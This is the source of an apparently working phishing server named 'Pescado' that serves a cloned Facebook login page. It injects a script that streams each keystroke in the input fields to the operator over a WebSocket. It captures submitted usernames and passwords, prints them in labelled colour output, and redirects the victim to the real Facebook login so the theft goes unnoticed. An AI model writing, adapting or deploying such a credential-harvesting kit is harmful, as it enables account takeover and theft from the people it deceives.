#!/usr/bin/env python3
import asyncio
import json
import os
import sys
import time
from urllib.parse import urlencode

from aiohttp import web

PORT = int(os.environ.get("PESCADO_PORT", "8080"))
SITE_DIR = os.environ.get("PESCADO_SITE", os.path.join(os.path.dirname(os.path.abspath(__file__)), "sites", "facebook"))
SITE_REDIRECT = os.environ.get("PESCADO_REDIRECT", "https://facebook.com/login")

MIME = {
    ".html": "text/html", ".htm": "text/html", ".css": "text/css", ".js": "application/javascript",
    ".svg": "image/svg+xml", ".png": "image/png", ".gif": "image/gif", ".jpg": "image/jpeg",
    ".jpeg": "image/jpeg", ".ico": "image/x-icon", ".json": "application/json", ".txt": "text/plain",
}

RESET = "\033[0m"
BOLD = "\033[1m"
CYAN = "\033[96m"
YELLOW = "\033[93m"
GREEN = "\033[92m"
DIM = "\033[2m"

WS_SCRIPT = """
<script>
(function () {
  var proto = location.protocol === "https:" ? "wss" : "ws";
  var ws;
  try { ws = new WebSocket(proto + "://" + location.host + "/ws"); } catch (e) { return; }
  ws.onopen = function () { console.log("live view connected"); };
  function send(field, value) {
    if (ws && ws.readyState === 1) ws.send(JSON.stringify({ field: field, value: value }));
  }
  function mirror() {
    var seen = {};
    document.querySelectorAll("input").forEach(function (inp) {
      var t = (inp.type || "text").toLowerCase();
      if (t === "hidden" || t === "checkbox" || t === "radio" || t === "submit" || t === "button") return;
      var name = inp.name || inp.id || ("field-" + inp.type);
      if (seen[name]) return; seen[name] = true;
      inp.addEventListener("input", function () { send("field", JSON.stringify({ name: name, value: inp.value })); });
    });
    document.querySelectorAll("form").forEach(function (f) {
      f.addEventListener("submit", function () { send("submit", ""); });
    });
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", mirror);
  else mirror();
})();
</script>
"""


def now():
    return time.strftime("%H:%M:%S")


def banner(msg):
    print(f"{BOLD}{CYAN}[{now()}]{RESET} {msg}", flush=True)


async def index(request):
    path = request.path.lstrip("/") or "index.html"
    file_path = os.path.normpath(os.path.join(SITE_DIR, path))
    if not file_path.startswith(SITE_DIR) or not os.path.isfile(file_path):
        return web.Response(status=404, text="Not Found")
    ext = os.path.splitext(file_path)[1]
    with open(file_path, "rb") as f:
        body = f.read()
    if ext == ".html":
        text = body.decode("utf-8", errors="replace")
        if "<body" in text:
            text = text.rsplit("</body>", 1)[0] + WS_SCRIPT + "</body>"
            return web.Response(body=text.encode(), content_type="text/html", charset="utf-8")
    return web.Response(body=body, content_type=MIME.get(ext, "application/octet-stream"))


async def post_capture(request):
    data = await request.post()
    fields = [(k, v) for k, v in data.items() if v and k not in ("jazoest", "lsd", "login_source")]
    print()
    print(f"{BOLD}{GREEN}{'═' * 58}{RESET}")
    print(f"{BOLD}{GREEN}  BOTÓN PULSADO / ENVÍO DEL FORMULARIO{RESET}")
    print(f"{BOLD}{GREEN}{'═' * 58}{RESET}")
    for k, v in fields:
        print(f"  {BOLD}{YELLOW}{k}{RESET} → {BOLD}{GREEN}{v}{RESET}")
    print()
    qs = urlencode(dict(fields)) if fields else ""
    target = SITE_REDIRECT + ("?" + qs if qs else "")
    return web.HTTPFound(target)


async def websocket_handler(request):
    ws = web.WebSocketResponse()
    await ws.prepare(request)
    banner(f"{GREEN}Cliente conectado a la página simulada{RESET}")
    try:
        async for msg in ws:
            if msg.type != web.WSMsgType.TEXT:
                continue
            try:
                data = json.loads(msg.data)
            except Exception:
                continue
            if data.get("field") == "submit":
                print()
                print(f"{BOLD}{GREEN}{'═' * 58}")
                print(f"  BOTÓN ENVIADO ({'FORMULARIO'})")
                print(f"{'═' * 58}{RESET}")
                continue
            payload = data.get("value", "")
            if isinstance(payload, dict):
                name = payload.get("name", "campo")
                value = payload.get("value", "")
                label = name.title()
                icon = "[email]" if "mail" in name.lower() or "email" in name.lower() else ("[pass]" if "pass" in name.lower() else "[?]")
                print(f"{BOLD}{CYAN}[{now()}]{RESET} {YELLOW}{icon}{RESET} {BOLD}{YELLOW}{label}{RESET} → {BOLD}{GREEN}{value}{RESET}", flush=True)
    except Exception:
        pass
    banner(f"{DIM}Cliente desconectado{RESET}")
    return ws


app = web.Application()
app.router.add_get("/", index)
app.router.add_post("/", post_capture)
app.router.add_post("/index.ph", post_capture)
app.router.add_post("/login.php", post_capture)
app.router.add_post("/login", post_capture)
app.router.add_post("/{path:.*}", post_capture)
app.router.add_get("/{path:.*}", index)
app.router.add_get("/ws", websocket_handler)


if __name__ == "__main__":
    print(f"Pescado sirviendo: {SITE_DIR}")
    print(f"URL local: http://localhost:{PORT}/")
    web.run_app(app, host="0.0.0.0", port=PORT)